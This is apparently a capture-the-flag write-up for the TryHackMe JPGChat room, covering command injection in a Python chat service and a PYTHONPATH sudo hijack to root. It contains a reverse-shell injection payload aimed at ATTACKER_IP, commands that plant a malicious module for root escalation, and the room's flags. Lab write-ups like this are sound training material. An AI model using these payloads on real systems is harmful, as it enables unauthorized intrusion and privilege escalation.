---
title: "TryHackMe JPGChat: Command Injection to PYTHONPATH Root"
date: 2027-01-01T16:25:00+05:30
lastmod: 2027-01-01T16:25:00+05:30
author: Animesh Roy
avatar: /img/avatar.jpeg
authorlink: https://anir0y.in
featureimage: img/thm-jpgchat/00-thumbnail.png

categories:
  - TryHackMe
tags:
  - tryhackme
  - thm
  - rooms
  - JPGChat
  - command injection
  - python
  - privilege escalation
  - PYTHONPATH
  - reverse shell
  - linux
  - ctf

draft: false
description: "A TryHackMe JPGChat walkthrough: exploit a command injection in the JPChat Python service to land a shell as wes, then hijack PYTHONPATH to escalate to root."
---

| <script src="https://tryhackme.com/badge/434937"></script>| <a class="twitter-follow-button" href="https://twitter.com/anir0y" data-size="large"> Follow @anir0y<a>|
|---|---|
|JPGChat |![JPGChat room icon](https://cdn-images.tryhackme.com/room-icons/6464b593bc73ebc287ea79253ffa4607.png)|

JPGChat is an easy TryHackMe room built around a deliberately sloppy custom chat server written in Python. There is no web app and no fancy service, just a raw TCP listener on port 3000 that takes your input and feeds it to the shell. The whole box is two bugs: a classic command injection in the "report a user" feature, and a sudo rule that keeps the `PYTHONPATH` variable, which turns a harmless looking helper script into a root shell. If you liked the sudo-misconfiguration finish here, the [TryHackMe Team](/post/thm-room-team/) boot2root walks a very similar privilege-escalation idea on a different service.

Everything below runs from the AttackBox against the target at `10.48.170.137`.

## Recon: one weird service on 3000

A standard service scan shows SSH and an unknown service on 3000 that introduces itself as JPChat:

![nmap scan and JPChat service banner captured from the AttackBox](img/thm-jpgchat/01-recon.png)

```
nmap -p22,3000 -Pn 10.48.170.137

PORT     STATE SERVICE
22/tcp   open  ssh
3000/tcp open  ppp
```

Connecting to 3000 with netcat prints the banner and the two commands the service understands:

```
Welcome to JPChat
the source code of this service can be found at our admin's github
MESSAGE USAGE: use [MESSAGE] to message the (currently) only channel
REPORT USAGE: use [REPORT] to report someone to the admins (with proof)
```

Two things matter here. The menu keywords are the literal bracketed strings `[MESSAGE]` and `[REPORT]`, not the bare words, and the banner openly tells you the source lives on the admin's GitHub.

## Reading the source: where the injection lives

The hint for the first flag points at the admin's GitHub. The banner names no user directly, but searching for the project turns up the repository `Mozzie-jpg/JPChat`, and the report form even prints the admin's name at runtime. Pull `jpchat.py` and the bug is immediate:

```python
def report_form():
    print ('this report will be read by Mozzie-jpg')
    your_name = input('your name:\n')
    report_text = input('your report:\n')
    os.system("bash -c 'echo %s > /opt/jpchat/logs/report.txt'" % your_name)
    os.system("bash -c 'echo %s >> /opt/jpchat/logs/report.txt'" % report_text)

def chatting_service():
    print ('MESSAGE USAGE: use [MESSAGE] to message the (currently) only channel')
    print ('REPORT USAGE: use [REPORT] to report someone to the admins (with proof)')
    message = input('')
    if message == '[REPORT]':
        report_form()
```

Both the name and the report text are pasted straight into an `os.system` call with string formatting, wrapped in `bash -c 'echo ... > file'`. Single quotes are the only thing standing between your input and the shell, and you control the input, so you can simply close the quote and run your own command.

## Foothold: command injection to a shell as wes

The `your name` value lands inside `bash -c 'echo %s > /opt/jpchat/logs/report.txt'`. Close the single quote, chain a command with a semicolon, and comment out the trailing junk with a hash. With a listener ready on the AttackBox (`nc -lvnp 4444`), the report flow looks like this:

```
nc 10.48.170.137 3000
...
[REPORT]
this report will be read by Mozzie-jpg
your name:
x'; bash -c "bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1" #
your report:
x
```

One real gotcha is worth calling out. The shell you spawn is a child of the per-connection JPChat process, so if you close the report connection the parent is torn down and your shell dies with it. Keep the report connection open (sending the payload from a small script that holds the socket works well), and the reverse shell stays alive. Once it lands you are the `wes` service account, and the first flag is sitting in the home directory:

```
id
uid=1001(wes) gid=1001(wes) groups=1001(wes)

cat /home/wes/user.txt
JPC{487030410a543503cbb59ece16178318}
```

The user flag is **`JPC{487030410a543503cbb59ece16178318}`**.

{{< ad >}}

## Privilege escalation: keep PYTHONPATH, hijack the import

The sudo rules for `wes` are the whole second half of the box:

```
sudo -l

Matching Defaults entries for wes on ubuntu-xenial:
    mail_badpass, env_keep+=PYTHONPATH

User wes may run the following commands on ubuntu-xenial:
    (root) SETENV: NOPASSWD: /usr/bin/python3 /opt/development/test_module.py
```

Two details combine into a root shell. `env_keep+=PYTHONPATH` tells sudo to preserve the `PYTHONPATH` environment variable across the privilege boundary, and `SETENV` lets you set environment variables on the command line. Now look at what the root-run script actually does:

```python
from compare import *
print(compare.Str('hello', 'hello', 'hello'))
```

It imports a module called `compare`. Python searches `PYTHONPATH` before anything else when resolving an import, and you control `PYTHONPATH`, so you decide which `compare.py` gets loaded. Drop a malicious module anywhere writable, point `PYTHONPATH` at it, and your code runs as root the moment the import happens:

```
echo 'import os' > /tmp/compare.py
echo 'os.system("/bin/bash")' >> /tmp/compare.py
sudo PYTHONPATH=/tmp /usr/bin/python3 /opt/development/test_module.py
```

The `from compare import *` line pulls in your module, your top-level `os.system("/bin/bash")` fires as root, and you are done. The `print(compare.Str(...))` that follows never matters, since your shell has already opened.

![PYTHONPATH library hijack giving a root shell and the root flag](img/thm-jpgchat/02-privesc-root.png)

```
id
uid=0(root) gid=0(root) groups=0(root)

cat /root/root.txt
JPC{665b7f2e59cf44763e5a7f070b081b0a}
```

The root flag is **`JPC{665b7f2e59cf44763e5a7f070b081b0a}`**, and the file even carries a thank-you note from the author to the people who helped build the room.

## Two takeaways

First, string formatting into `os.system` is command injection every time, no matter how "internal" the input feels. The report form here trusted a value that comes straight off the wire, and a single quote plus a semicolon was enough to turn a log-writing helper into remote code execution. Build shell commands with argument lists, not string interpolation, or avoid the shell entirely.

Second, `env_keep` and `SETENV` on a sudo rule quietly extend the attacker's reach into the program you are allowed to run. Preserving `PYTHONPATH` across sudo means any script that does a relative import is a module-hijack waiting to happen. When you audit sudoers, read the kept environment as carefully as the command itself, because `LD_PRELOAD`, `LD_LIBRARY_PATH` and `PYTHONPATH` all turn "run this one safe binary" into "run my code as root".

Room solved 100%: 1 task, 2 answers.
